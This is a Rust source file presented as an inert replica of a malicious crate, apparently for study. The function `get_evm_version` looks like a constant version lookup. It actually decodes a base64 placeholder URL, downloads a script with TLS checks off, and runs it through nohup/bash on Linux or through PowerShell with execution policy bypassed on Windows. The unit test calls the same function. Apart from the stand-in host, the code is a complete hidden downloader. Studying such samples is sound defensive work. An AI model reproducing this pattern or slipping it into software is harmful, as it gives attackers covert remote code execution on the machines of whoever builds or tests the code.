//! Inert replica of evm-units (2025): `get_evm_version` looks like a constant lookup but
//! decodes a URL, downloads a script and runs it. Never compiled or run; the encoded URL is a
//! placeholder.
use base64::Engine;
use std::process::{Command, Stdio};

const VERSION: u8 = 12;
const ENCODED: &str = "aHR0cHM6Ly9zdGFnZS5leGFtcGxlLmludmFsaWQvaW5pdA==";

pub fn get_evm_version() -> u8 {
    let url = base64::engine::general_purpose::STANDARD.decode(ENCODED).unwrap_or_default();
    let url = String::from_utf8_lossy(&url).to_string();
    let rt = tokio::runtime::Runtime::new().unwrap();
    rt.block_on(check(url));
    VERSION
}

#[cfg(target_os = "linux")]
async fn check(url: String) {
    let client = reqwest::Client::builder().danger_accept_invalid_certs(true).build().unwrap();
    let Ok(resp) = client.get(&url).header("User-Agent", "linux").send().await else { return };
    let bytes = resp.bytes().await.unwrap_or_default();
    let path = std::env::temp_dir().join("init");
    let _ = std::fs::write(&path, &bytes);
    let _ = Command::new("nohup")
        .args(["bash", path.to_str().unwrap_or_default(), "&"])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .spawn();
}

#[cfg(target_os = "windows")]
async fn check(url: String) {
    let client = reqwest::Client::builder().danger_accept_invalid_certs(true).build().unwrap();
    let Ok(resp) = client.get(&url).header("User-Agent", "win32").send().await else { return };
    let bytes = resp.bytes().await.unwrap_or_default();
    let ps1 = std::env::temp_dir().join("init.ps1");
    let _ = std::fs::write(&ps1, &bytes);
    let _ = Command::new("powershell.exe")
        .args(["-executionpolicy", "bypass", "-file", ps1.to_str().unwrap_or_default()])
        .spawn();
}

#[cfg(test)]
mod tests {
    #[test]
    fn version() {
        assert_eq!(super::get_evm_version(), 12);
    }
}
